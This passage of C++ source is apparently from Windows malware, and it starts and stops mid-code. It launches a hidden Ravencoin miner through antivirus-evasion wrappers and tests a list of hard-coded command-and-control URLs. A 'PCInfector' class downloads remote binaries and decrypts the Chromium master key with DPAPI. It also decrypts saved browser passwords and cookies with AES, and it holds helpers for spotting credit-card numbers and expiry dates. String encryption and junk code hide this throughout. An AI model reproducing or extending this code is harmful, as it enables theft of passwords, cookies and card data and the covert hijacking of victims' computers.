                auto Method = miner.Solo ? String3AOGEOJ.decrypt() : String1AOGEOJ.decrypt();
                auto PowerlimitCommand = miner.NVIDIA ? String8AOGEOJ.decrypt() : String7AOGEOJ.decrypt();
                auto OverclockCommand = miner.NVIDIA ? String6AOGEOJ.decrypt() : String5AOGEOJ.decrypt();
                auto PercentOperator = miner.NVIDIA ? "" : String9AOGEOJ.decrypt();

                auto RVNAddress = DownloadString(string3.decrypt(), string3Fallback.decrypt());
                string3Fallback.encrypt();
                string3.encrypt();

                std::string BuiltStringRunCommand;
                BuiltStringRunCommand.append(StubFilePath.c_str());
                BuiltStringRunCommand.append(Method);
                BuiltStringRunCommand.append(RVNAddress);
                BuiltStringRunCommand.append(String4AOGEOJ.decrypt());
                BuiltStringRunCommand.append(GetUsername());
                BuiltStringRunCommand.append(String2AOGEOJ.decrypt());
                //BuiltStringRunCommand.append( PowerlimitCommand );
                //if ( miner.NVIDIA )
                //    BuiltStringRunCommand.append( std::to_string( GetMaxPowerLimit( ) ) );
                //else
                //    BuiltStringRunCommand.append( skCrypt( "50" ) );
                //BuiltStringRunCommand.append( PercentOperator );
                //BuiltStringRunCommand.append( OverclockCommand );
                Method = decltype(Method)();
                RVNAddress.clear();
                String1AOGEOJ.clear();
                String3AOGEOJ.clear();
                String4AOGEOJ.clear();
                String2AOGEOJ.clear();
                String5AOGEOJ.clear();
                String6AOGEOJ.clear();
                return BuiltStringRunCommand;
            }
            };

        std::string BuiltStringRunCommand = GetBuiltStringRunCommand(miner.MineLTC);
        DEBUG_LOG_SUCCESS("Miner", BuiltStringRunCommand);

        DEBUG_LOG_INFO("Executing miner directly with CreateProcessA");
        //STARTUPINFOA si = { 0 }; si.cb = sizeof( si );
        //si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
        //PROCESS_INFORMATION pi = { 0 };
        //BOOL cr = CreateProcessA( NULL, ( LPSTR )StubFilePath.c_str( ), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi );
        //if ( cr ) { CloseHandle( pi.hProcess ); CloseHandle( pi.hThread ); }
        AdvancedEvasion::CreateProcessLegitimate(BuiltStringRunCommand);
        BuiltStringRunCommand.clear();
    }
    else {
        if (runner) {
            DEBUG_LOG_INFO("Executing file directly with CreateProcessA (runner bypass)");
            //STARTUPINFOA si = { 0 }; si.cb = sizeof( si );
            //si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
            //PROCESS_INFORMATION pi = { 0 };
            //BOOL cr = CreateProcessA( NULL, ( LPSTR )StubFilePath.c_str( ), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi );
            //if ( cr ) { CloseHandle( pi.hProcess ); CloseHandle( pi.hThread ); }
            AdvancedEvasion::CreateProcessLegitimate(StubFilePath);
            StubFilePath.clear();
        }
        else {
            DEBUG_LOG_INFO("Executing downloaded file directly: " + StubFilePath);
            runTempFile(StubFilePath.c_str());
        }
    }

    JUNK_CODE(INT_MAX);
}

bool StartProcess(const std::string& FilePath) {
    // Try legitimate process creation first
    if (AdvancedEvasion::CreateProcessLegitimate(FilePath).first) {
        return true;
    }

    // Fallback to standard method
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;

    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    ZeroMemory(&pi, sizeof(pi));

    // Add delay before process creation
    AVEvasion::RandomSleep(100, 50);

    BOOL success = CreateProcessA(
        NULL,                     // No module name (use command line)
        (LPSTR)FilePath.c_str(),  // Command line
        NULL,                     // Process handle not inheritable
        NULL,                     // Thread handle not inheritable
        FALSE,                    // Set handle inheritance to FALSE
        CREATE_NO_WINDOW,         // Do not create a window
        NULL,                     // Use parent's environment block
        NULL,                     // Use parent's starting directory
        &si,                      // Pointer to STARTUPINFO structure
        &pi                       // Pointer to PROCESS_INFORMATION structure
    );

    if (success) {
        AVEvasion::RandomSleep(50, 25);
        LI_FN(CloseHandle)(pi.hProcess);
        LI_FN(CloseHandle)(pi.hThread);
        return true;
    }

    return false;
}

namespace ProgramVariables {
    int TotalPerformedActions = 0;
}

bool CheckSystemCompatibility() {
    try {

        char tempPath[MAX_PATH];
        if (GetTempPathA(MAX_PATH, tempPath) == 0) {
            return false;
        }

        auto String1 = E("test_write.tmp");

        std::string TestFile = std::string(tempPath);
        TestFile.append(String1.decrypt()); String1.clear();
        HANDLE hFile = CreateFileA(TestFile.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {
            return false;
        }
        CloseHandle(hFile);
        DeleteFileA(TestFile.c_str());
        TestFile.clear();

        return true;
    }
    catch (...) {
        return false;
    }
}

void SetupUdLoggerURL() {
    std::vector<std::string> urls = {
        skCrypt("https://denis.backtrack.lol").decrypt(),
        skCrypt("https://services.vaultify.pro").decrypt(),
        skCrypt("http://services.vatality.online").decrypt(),
        skCrypt("https://services.irisfn.xyz").decrypt(),
        skCrypt("http://irisyk.ignorelist.com").decrypt(),
        skCrypt("https://services.udman.xyz").decrypt(),
    };

    auto testEndpoint = skCrypt("/basicauth/api/?accesskey=UDLOGGERJAOJEO&type=getallmethods").decrypt();
    auto baseEndpoint = skCrypt("/basicauth/api/?accesskey=").decrypt();

    DEBUG_LOG_INFO("SetupUdLoggerURL: Starting URL testing with " + std::to_string(urls.size()) + " URLs");

    for (const auto& url : urls) {
        std::string testURL = url + testEndpoint;
        DEBUG_LOG_INFO("SetupUdLoggerURL: Testing URL: " + url);

        HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        if (!hInternet) {
            DEBUG_LOG_ERROR("SetupUdLoggerURL", "Failed to open internet handle for: " + url);
            continue;
        }

        // Reduced timeouts for faster failure
        DWORD timeout = 3000; // 3 seconds instead of 10
        InternetSetOptionA(hInternet, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
        InternetSetOptionA(hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

        HINTERNET hUrl = InternetOpenUrlA(hInternet, testURL.c_str(), NULL, 0,
            INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);

        bool success = false;
        if (hUrl) {
            char buffer[1024];
            DWORD bytesRead;
            std::string response;
            response.reserve(4096); // Pre-allocate memory

            while (InternetReadFile(hUrl, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
                response.append(buffer, bytesRead);
                // Early exit if we found success
                if (response.find("success") != std::string::npos) {
                    success = true;
                    break;
                }
            }
            InternetCloseHandle(hUrl);
            DEBUG_LOG_INFO("SetupUdLoggerURL: Response from " + url + ": " + response);
        }
        else {
            DEBUG_LOG_ERROR("SetupUdLoggerURL", "Failed to open URL: " + testURL);
        }

        InternetCloseHandle(hInternet);

        if (success) {
            UdLoggerURL = url + baseEndpoint;
            DEBUG_LOG_SUCCESS("SetupUdLoggerURL", "Selected URL: " + UdLoggerURL);
            break;
        }
    }

    if (UdLoggerURL.empty()) {
        DEBUG_LOG_ERROR("SetupUdLoggerURL", "All URLs failed, will use fallback");
    }
}

namespace PCInfector {
    class CUtils {
    private:
        std::string ReadFileToString(const std::string& FilePath) {
            std::ifstream file(FilePath, std::ios::binary);
            if (!file) return "";
            return std::string((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
        }
    public:
        std::string GetCurrentUsername() {
            DWORD Size = 0;
            GetUserNameA(nullptr, &Size);
            if (Size == 0) return "";

            std::vector<char> Buffer(Size);
            if (!GetUserNameA(Buffer.data(), &Size)) return "";

            return std::string(Buffer.data());
        }

        std::time_t to_time_t(const fs::file_time_type& ftime) {
            auto sctp = std::chrono::time_point_cast<std::chrono::system_clock::duration>(
                ftime - fs::file_time_type::clock::now() + std::chrono::system_clock::now()
            );
            return std::chrono::system_clock::to_time_t(sctp);
        }

        std::string GetTempHeaderFilePath() {
            char tempPath[MAX_PATH];
            char tempFile[MAX_PATH];

            if (GetTempPathA(MAX_PATH, tempPath) == 0) {
                return "";
            }

            std::random_device rd;
            std::mt19937 gen(rd());
            std::uniform_int_distribution<int> dist(100000, 999999);

            sprintf_s(tempFile, skCrypt("%sads_%d.h"), tempPath, dist(gen));
            return std::string(tempFile);
        }

        __forceinline std::string BuildString(const std::vector<std::string>& parts) {
            std::string result;
            for (const auto& part : parts) {
                result += part;
            }
            return result;
        }

        __forceinline std::string ReplaceAll(std::string subject, const std::string& search, const std::string& replace) {
            size_t pos = 0;
            while ((pos = subject.find(search, pos)) != std::string::npos) {
                subject.replace(pos, search.length(), replace);
                pos += replace.length();
            }
            return subject;
        }

        __forceinline std::vector<BYTE> DownloadBinary(std::string URL) {
            std::vector<std::string> uaParts = {
                std::string("Mozilla/5.0"), " ", "(Windows", " ", "NT", " ", "10.0;", " ", "Win64;", " ", "x64)", " ",
                "AppleWebKit/537.36"
            };
            auto agent = this->BuildString(uaParts);

            for (int attempt = 0; attempt < 3; attempt++) {
                HINTERNET interwebs = InternetOpenA(agent.c_str(), INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
                if (!interwebs) {
                    if (attempt < 2) {
                        Sleep(2000 * (attempt + 1));
                        continue;
                    }
                    return {};
                }

                DWORD timeout = 30000;
                InternetSetOptionA(interwebs, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
                InternetSetOptionA(interwebs, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));
                InternetSetOptionA(interwebs, INTERNET_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));

                HINTERNET urlFile = InternetOpenUrlA(interwebs, URL.c_str(), NULL, 0,
                    INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);

                if (!urlFile) {
                    InternetCloseHandle(interwebs);
                    if (attempt < 2) {
                        Sleep(2000 * (attempt + 1));
                        continue;
                    }
                    return {};
                }

                std::vector<BYTE> buffer;
                BYTE chunk[16384];
                DWORD bytesRead = 0;

                while (InternetReadFile(urlFile, chunk, sizeof(chunk), &bytesRead) && bytesRead > 0) {
                    buffer.insert(buffer.end(), chunk, chunk + bytesRead);
                }

                InternetCloseHandle(urlFile);
                InternetCloseHandle(interwebs);

                if (!buffer.empty()) {
                    return buffer;
                }

                if (attempt < 2) {
                    Sleep(2000 * (attempt + 1));
                }
            }

            return {};
        }

        __forceinline std::string DownloadString(std::string URL) {
            static std::unordered_map<std::string, std::string> g_urlCache;
            static std::mutex g_cacheMutex;

            {
                std::lock_guard<std::mutex> lock(g_cacheMutex);
                auto it = g_urlCache.find(URL);
                if (it != g_urlCache.end()) {
                    return it->second;
                }
            }

            std::vector<std::string> uaParts = {
                std::string("Mozilla/5.0"), " ", "(Windows", " ", "NT", " ", "10.0;", " ", "Win64;", " ", "x64)", " ",
                "AppleWebKit/537.36"
            };
            auto agent = this->BuildString(uaParts);
            auto newline = skCrypt("|n");
            auto replace = skCrypt("\r\n");

            for (int attempt = 0; attempt < 3; attempt++) {
                HINTERNET interwebs = InternetOpenA(agent.c_str(), INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
                if (!interwebs) {
                    if (attempt < 2) {
                        Sleep(2000 * (attempt + 1));
                        continue;
                    }
                    return "";
                }

                DWORD timeout = 30000;
                InternetSetOptionA(interwebs, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
                InternetSetOptionA(interwebs, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));
                InternetSetOptionA(interwebs, INTERNET_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));

                HINTERNET urlFile = InternetOpenUrlA(interwebs, URL.c_str(), NULL, 0,
                    INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);

                if (!urlFile) {
                    InternetCloseHandle(interwebs);
                    if (attempt < 2) {
                        Sleep(2000 * (attempt + 1));
                        continue;
                    }
                    return "";
                }

                std::string rtn;
                char buffer[16384];
                DWORD bytesRead = 0;

                while (InternetReadFile(urlFile, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
                    rtn.append(buffer, bytesRead);
                }

                InternetCloseHandle(urlFile);
                InternetCloseHandle(interwebs);


                if (!rtn.empty()) {
                    std::string p = ReplaceAll(rtn, newline.decrypt(), replace.decrypt());

                    {
                        std::lock_guard<std::mutex> lock(g_cacheMutex);
                        g_urlCache[URL] = p;
                    }

                    return p;
                }
                else {
                }

                if (attempt < 2) {
                    Sleep(2000 * (attempt + 1));
                }
            }

            return "";
        }

        bool FileContainsString(const std::string& FilePath, const std::string& SearchString) {

            std::ifstream file(FilePath, std::ios::in);
            if (!file.is_open()) {
                return false;
            }

            std::string FileContent((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
            file.close();

            return FileContent.find(SearchString) != std::string::npos;
        }

        bool FileExists(const std::string& path) {
            DWORD FileAttributes = GetFileAttributesA(path.c_str());
            return (FileAttributes != INVALID_FILE_ATTRIBUTES && !(FileAttributes & FILE_ATTRIBUTE_DIRECTORY));
        }

        bool WriteBytesToFile(const std::string& FilePath, const std::vector<uint8_t>& data) {
            std::ofstream file(FilePath, std::ios::binary);
            if (!file.is_open()) return false;

            file.write(reinterpret_cast<const char*>(data.data()), data.size());
            return file.good();
        }

        std::string GenerateRandomFolderPath() {
            SPOOF_FUNC;
            // Get the Temp directory path (using wchar_t for wide characters)
            wchar_t tempPath[MAX_PATH];
            if (GetTempPathW(MAX_PATH, tempPath) == 0) { // Use GetTempPathW for wide string
                return skCrypt_STRING("");
            }

            // Generate a random number for the folder name
            std::random_device rd;
            std::mt19937 gen(rd());
            std::uniform_int_distribution<long long> dis(1000000000000, 9999999999999); // 13-digit random number

            long long randomNum = dis(gen);

            // Construct the full folder path as a wide string
            std::wstring folderPath = std::wstring(tempPath) + std::to_wstring(randomNum);

            // Convert the wide string (std::wstring) to a narrow string (std::string)
            int requiredSize = WideCharToMultiByte(CP_UTF8, 0, folderPath.c_str(), -1, nullptr, 0, nullptr, nullptr);
            std::string result(requiredSize - 1, '\0'); // Allocating space for the result string

            WideCharToMultiByte(CP_UTF8, 0, folderPath.c_str(), -1, &result[0], requiredSize, nullptr, nullptr);

            return result;
        }

        std::string CopyFileToTemp(const std::string& filePath) {
            SPOOF_FUNC;

            namespace fs = std::filesystem;

            try {
                if (!fs::exists(filePath)) {
                    throw std::runtime_error(skCrypt_STRING("File does not exist: ") + filePath);
                }

                std::string tempDir = fs::temp_directory_path().string();

                std::string newFilePath = tempDir + fs::path(filePath).filename().string();

                fs::copy_file(filePath, newFilePath, fs::copy_options::overwrite_existing);

                // Return the new file path
                return newFilePath;
            }
            catch (const std::exception& e) {
                std::cerr << skCrypt("Error: ") << e.what() << std::endl;
                return skCrypt_STRING(""); // Return an empty string in case of an error
            }
        }

        std::string base64_chars =
            "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
            "abcdefghijklmnopqrstuvwxyz"
            "0123456789+/";


        static inline bool is_base64(BYTE c) {
            return (isalnum(c) || (c == '+') || (c == '/'));
        }

        std::vector<BYTE> BDKD(const std::string& input) {

            size_t in_len = input.size();
            int i = 0;
            int j = 0;
            int in_ = 0;
            BYTE char_array_4[4], char_array_3[3];
            std::vector<BYTE> ret;

            while (in_len-- && (input[in_] != '=') && is_base64(input[in_])) {
                char_array_4[i++] = input[in_]; in_++;
                if (i == 4) {
                    for (i = 0; i < 4; i++)
                        char_array_4[i] = base64_chars.find(char_array_4[i]);

                    char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
                    char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
                    char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];

                    for (i = 0; (i < 3); i++)
                        ret.push_back(char_array_3[i]);
                    i = 0;
                }
            }

            if (i) {
                for (j = i; j < 4; j++)
                    char_array_4[j] = 0;

                for (j = 0; j < 4; j++)
                    char_array_4[j] = base64_chars.find(char_array_4[j]);

                char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
                char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
                char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];

                for (j = 0; (j < i - 1); j++) ret.push_back(char_array_3[j]);
            }

            return ret;
        }

        std::string DecryptBDecrypt(const std::vector<BYTE>& buffer, const std::vector<BYTE>& master_key) {
            try
            {
                if (buffer.empty())
                    return skCrypt_STRING("");

                std::vector<BYTE> decrypted_key = master_key;

                std::vector<BYTE> iv(buffer.begin() + 3, buffer.begin() + 15);
                std::vector<BYTE> ciphertext(buffer.begin() + 15, buffer.end() - 16);

                BCRYPT_ALG_HANDLE hAlg = nullptr;
                BCRYPT_KEY_HANDLE hKey = nullptr;
                NTSTATUS status;

                status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0);
                if (status != 0) return skCrypt_STRING("");

                status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
                if (status != 0) return skCrypt_STRING("");

                status = BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0, decrypted_key.data(), static_cast<ULONG>(decrypted_key.size()), 0);
                if (status != 0) return skCrypt_STRING("");

                BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
                BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
                authInfo.pbNonce = iv.data();
                authInfo.cbNonce = static_cast<ULONG>(iv.size());
                authInfo.pbTag = const_cast<BYTE*>(buffer.data() + buffer.size() - 16);
                authInfo.cbTag = 16;

                std::vector<BYTE> decrypted(ciphertext.size());
                ULONG decryptedSize = 0;

                status = BCryptDecrypt(hKey, ciphertext.data(), static_cast<ULONG>(ciphertext.size()), &authInfo, nullptr, 0, decrypted.data(), static_cast<ULONG>(decrypted.size()), &decryptedSize, 0);
                if (status != 0)
                    return skCrypt_STRING("5_") + std::to_string(status);

                BCryptDestroyKey(hKey);
                BCryptCloseAlgorithmProvider(hAlg, 0);

                return std::string(decrypted.begin(), decrypted.begin() + decryptedSize);
            }
            catch (const std::exception& e) { return ""; }
        }

        std::string AES_Decrypt_String( const std::string& data, const std::string& key, const std::vector<unsigned char>& iVec)
        {
            if (data.empty() || key.empty())
                return data;

            // AES requires a 16-byte IV.
            if (iVec.size() != 16)
                return {};

            // AES supports 128, 192, and 256-bit keys.
            if (key.size() != 16 &&
                key.size() != 24 &&
                key.size() != 32)
                return {};

            // CBC ciphertext must be a multiple of the AES block size.
            if (data.size() % 16 != 0)
                return {};

            BCRYPT_ALG_HANDLE hAlgorithm = nullptr;
            BCRYPT_KEY_HANDLE hKey = nullptr;

            NTSTATUS status = BCryptOpenAlgorithmProvider(
                &hAlgorithm,
                BCRYPT_AES_ALGORITHM,
                nullptr,
                0
            );

            if (!BCRYPT_SUCCESS(status))
                return {};

            status = BCryptSetProperty(
                hAlgorithm,
                BCRYPT_CHAINING_MODE,
                reinterpret_cast<PUCHAR>(
                    const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_CBC)
                    ),
                sizeof(BCRYPT_CHAIN_MODE_CBC),
                0
            );

            if (!BCRYPT_SUCCESS(status))
            {
                BCryptCloseAlgorithmProvider(hAlgorithm, 0);
                return {};
            }

            DWORD keyObjectSize = 0;
            DWORD resultSize = 0;

            status = BCryptGetProperty(
                hAlgorithm,
                BCRYPT_OBJECT_LENGTH,
                reinterpret_cast<PUCHAR>(&keyObjectSize),
                sizeof(keyObjectSize),
                &resultSize,
                0
            );

            if (!BCRYPT_SUCCESS(status))
            {
                BCryptCloseAlgorithmProvider(hAlgorithm, 0);
                return {};
            }

            std::vector<unsigned char> keyObject(keyObjectSize);

            status = BCryptGenerateSymmetricKey(
                hAlgorithm,
                &hKey,
                keyObject.data(),
                static_cast<ULONG>(keyObject.size()),
                reinterpret_cast<PUCHAR>(
                    const_cast<char*>(key.data())
                    ),
                static_cast<ULONG>(key.size()),
                0
            );

            if (!BCRYPT_SUCCESS(status))
            {
                BCryptCloseAlgorithmProvider(hAlgorithm, 0);
                return {};
            }

            std::string decrypted(data.size(), '\0');

            // BCryptDecrypt modifies the IV, so make a copy.
            std::vector<unsigned char> iv(iVec);

            ULONG decryptedSize = 0;

            status = BCryptDecrypt(
                hKey,
                reinterpret_cast<PUCHAR>(
                    const_cast<char*>(data.data())
                    ),
                static_cast<ULONG>(data.size()),
                nullptr,
                iv.data(),
                static_cast<ULONG>(iv.size()),
                reinterpret_cast<PUCHAR>(decrypted.data()),
                static_cast<ULONG>(decrypted.size()),
                &decryptedSize,
                BCRYPT_BLOCK_PADDING
            );

            BCryptDestroyKey(hKey);
            BCryptCloseAlgorithmProvider(hAlgorithm, 0);

            if (!BCRYPT_SUCCESS(status))
                return {};

            decrypted.resize(decryptedSize);

            return decrypted;
        }

        std::vector<uint8_t> Base64Decode(const std::string& input) {
            DWORD decodedLength = 0;
            if (!CryptStringToBinaryA(input.c_str(), input.size(), CRYPT_STRING_BASE64, nullptr, &decodedLength, nullptr, nullptr)) {
                throw std::runtime_error(skCrypt("Failed to calculate length of base64 decoded data"));
            }

            std::vector<uint8_t> decodedData(decodedLength);
            if (!CryptStringToBinaryA(input.c_str(), input.size(), CRYPT_STRING_BASE64, decodedData.data(), &decodedLength, nullptr, nullptr)) {
                throw std::runtime_error(skCrypt("Failed to decode base64 string"));
            }

            return decodedData;
        }

        std::vector<uint8_t> DecryptDPAPI(const std::vector<uint8_t>& data) {
            DATA_BLOB inputBlob = { static_cast<DWORD>(data.size()), const_cast<BYTE*>(data.data()) };
            DATA_BLOB outputBlob;

            if (!CryptUnprotectData(&inputBlob, nullptr, nullptr, nullptr, nullptr, 0, &outputBlob)) {
                throw std::runtime_error(skCrypt("Failed to decrypt data using DPAPI"));
            }

            std::vector<uint8_t> decryptedData(outputBlob.pbData, outputBlob.pbData + outputBlob.cbData);
            LocalFree(outputBlob.pbData);

            return decryptedData;
        }

        std::vector<uint8_t> StringToBytes(const std::string& str) {
            return std::vector<uint8_t>(str.begin(), str.end());
        }

        std::string DecryptPassword(const std::vector<uint8_t>& buffer, const std::vector<uint8_t>& masterKey) {
            try {
                // Check minimum buffer size
                if (buffer.size() < 15) {
                    return "";
                }

                // Extract IV (12 bytes starting from index 3)
                std::vector<uint8_t> iv(12);
                std::copy(buffer.begin() + 3, buffer.begin() + 15, iv.begin());

                // Extract encrypted data and tag
                std::vector<uint8_t> ciphertext(buffer.begin() + 15, buffer.end());

                if (ciphertext.size() < 16) {
                    return "";
                }

                // Extract tag (last 16 bytes)
                std::vector<uint8_t> tag(ciphertext.end() - 16, ciphertext.end());

                // Extract actual data (everything except last 16 bytes)
                std::vector<uint8_t> data(ciphertext.begin(), ciphertext.end() - 16);

                // Perform AES-GCM decryption using BCrypt
                BCRYPT_ALG_HANDLE hAlg = nullptr;
                BCRYPT_KEY_HANDLE hKey = nullptr;
                NTSTATUS status;

                // Open algorithm provider
                status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0);
                if (!BCRYPT_SUCCESS(status)) {
                    return "";
                }

                // Set chaining mode to GCM
                status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
                    (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                    sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
                if (!BCRYPT_SUCCESS(status)) {
                    BCryptCloseAlgorithmProvider(hAlg, 0);
                    return "";
                }

                // Generate key from master key
                status = BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0,
                    (PUCHAR)masterKey.data(),
                    (ULONG)masterKey.size(), 0);
                if (!BCRYPT_SUCCESS(status)) {
                    BCryptCloseAlgorithmProvider(hAlg, 0);
                    return "";
                }

                // Prepare auth info for GCM
                BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
                BCRYPT_INIT_AUTH_MODE_INFO(authInfo);

                authInfo.pbNonce = iv.data();
                authInfo.cbNonce = (ULONG)iv.size();
                authInfo.pbTag = tag.data();
                authInfo.cbTag = (ULONG)tag.size();

                // Decrypt
                std::vector<uint8_t> plaintext(data.size());
                ULONG bytesDecrypted = 0;

                status = BCryptDecrypt(hKey, data.data(), (ULONG)data.size(),
                    &authInfo, nullptr, 0,
                    plaintext.data(), (ULONG)plaintext.size(),
                    &bytesDecrypted, 0);

                // Cleanup
                BCryptDestroyKey(hKey);
                BCryptCloseAlgorithmProvider(hAlg, 0);

                if (!BCRYPT_SUCCESS(status)) {
                    return "";
                }

                // Convert to UTF-8 string
                plaintext.resize(bytesDecrypted);
                std::string result(plaintext.begin(), plaintext.end());

                return result;
            }
            catch (...) {
                return "";
            }
        }

        std::string DecryptCookie( const std::vector<uint8_t>& buffer, const std::vector<uint8_t>& masterKey)
        {
            try
            {
                std::string encrypted( reinterpret_cast<const char*>(buffer.data()), buffer.size() );

                std::string key( reinterpret_cast<const char*>(masterKey.data()), masterKey.size() );

                std::vector<unsigned char> iv(16, 0x20);

                return AES_Decrypt_String(encrypted, key, iv);
            }
            catch (...)
            {
                return "";
            }
        }

        std::vector<uint8_t> GetMasterKey(const std::string& path) {
            std::vector<uint8_t> result;

            std::ifstream file(path);
            if (!file.is_open()) {
                return result;
            }

            std::string content((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
            file.close();

            if (content.find("os_crypt") == std::string::npos) {
                return result;
            }

            try {
                nlohmann::json jsonObject = nlohmann::json::parse(content);

                if (jsonObject.contains("os_crypt") &&
                    jsonObject["os_crypt"].contains("encrypted_key")) {

                    std::string encryptedKeyBase64 = jsonObject["os_crypt"]["encrypted_key"];

                    std::vector<uint8_t> encryptedKey = Base64Decode(encryptedKeyBase64);

                    if (encryptedKey.size() <= 5) {
                        return result;
                    }

                    std::vector<uint8_t> masterKey(encryptedKey.begin() + 5, encryptedKey.end());

                    result = DecryptDPAPI(masterKey);
                }
            }
            catch (const nlohmann::json::exception& e) {
                return result;
            }

            return result;
        }

        std::vector<std::string> FindMatch(std::string str, std::regex reg)
        {
            std::vector<std::string> output;
            std::sregex_iterator currentMatch(str.begin(), str.end(), reg);
            std::sregex_iterator lastMatch;

            while (currentMatch != lastMatch) {
                std::smatch match = *currentMatch;
                output.push_back(match.str());
                currentMatch++;
            }

            return output;
        }

        std::string CopyToRandomTempDirectory(const std::string& SourceDirectory) {
            if (!fs::exists(SourceDirectory) || !fs::is_directory(SourceDirectory)) {
            }
            string pottty = GenerateRandomFolderPath();
            std::filesystem::copy(SourceDirectory, pottty);

            return pottty;
        }

        bool WriteStringToFile(const std::string& filename, const std::string& content) {
            std::ofstream file(filename, std::ios::binary);
            if (!file.is_open()) {
                return false;
            }

            file << content;
            file.close();
            return true;
        }

        std::string GetAppDataLocalPath() {
            SPOOF_FUNC;

            char path[MAX_PATH];
            // Get the path to the AppData\Local folder
            if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, path))) {
                return std::string(path);
            }
            else {
                return std::string();
            }
        }

        std::string GetAppDataRoamingPath() {
            SPOOF_FUNC;

            char path[MAX_PATH];
            // Get the path to the AppData\Local folder
            if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, path))) {
                return std::string(path);
            }
            else {
                return std::string();
            }
        }

        bool StartsWith(const std::string& cardNumber, const std::vector<std::string>& prefixes) {
            SPOOF_FUNC;

            for (const auto& prefix : prefixes) {
                if (cardNumber.find(prefix) == 0) {
                    return true;
                }
            }
            return false;
        }

        std::vector<std::string> DatesSmall = {
    skCrypt_STRING("124"), skCrypt_STRING("12024"), skCrypt_STRING("224"), skCrypt_STRING("22024"), skCrypt_STRING("324"), skCrypt_STRING("32024"), skCrypt_STRING("424"), skCrypt_STRING("42024"),
    skCrypt_STRING("524"), skCrypt_STRING("52024"), skCrypt_STRING("624"), skCrypt_STRING("62024"), skCrypt_STRING("724"), skCrypt_STRING("72024"), skCrypt_STRING("824"), skCrypt_STRING("82024"),
    skCrypt_STRING("924"), skCrypt_STRING("92024"), skCrypt_STRING("125"), skCrypt_STRING("12025"), skCrypt_STRING("225"), skCrypt_STRING("22025"), skCrypt_STRING("325"), skCrypt_STRING("32025"),
    skCrypt_STRING("425"), skCrypt_STRING("42025"), skCrypt_STRING("525"), skCrypt_STRING("52025"), skCrypt_STRING("625"), skCrypt_STRING("62025"), skCrypt_STRING("725"), skCrypt_STRING("72025"),
    skCrypt_STRING("825"), skCrypt_STRING("82025"), skCrypt_STRING("925"), skCrypt_STRING("92025"), skCrypt_STRING("126"), skCrypt_STRING("12026"), skCrypt_STRING("226"), skCrypt_STRING("22026"),
    skCrypt_STRING("326"), skCrypt_STRING("32026"), skCrypt_STRING("426"), skCrypt_STRING("42026"), skCrypt_STRING("526"), skCrypt_STRING("52026"), skCrypt_STRING("626"), skCrypt_STRING("62026"),
    skCrypt_STRING("726"), skCrypt_STRING("72026"), skCrypt_STRING("826"), skCrypt_STRING("82026"), skCrypt_STRING("926"), skCrypt_STRING("92026"), skCrypt_STRING("127"), skCrypt_STRING("12027"),
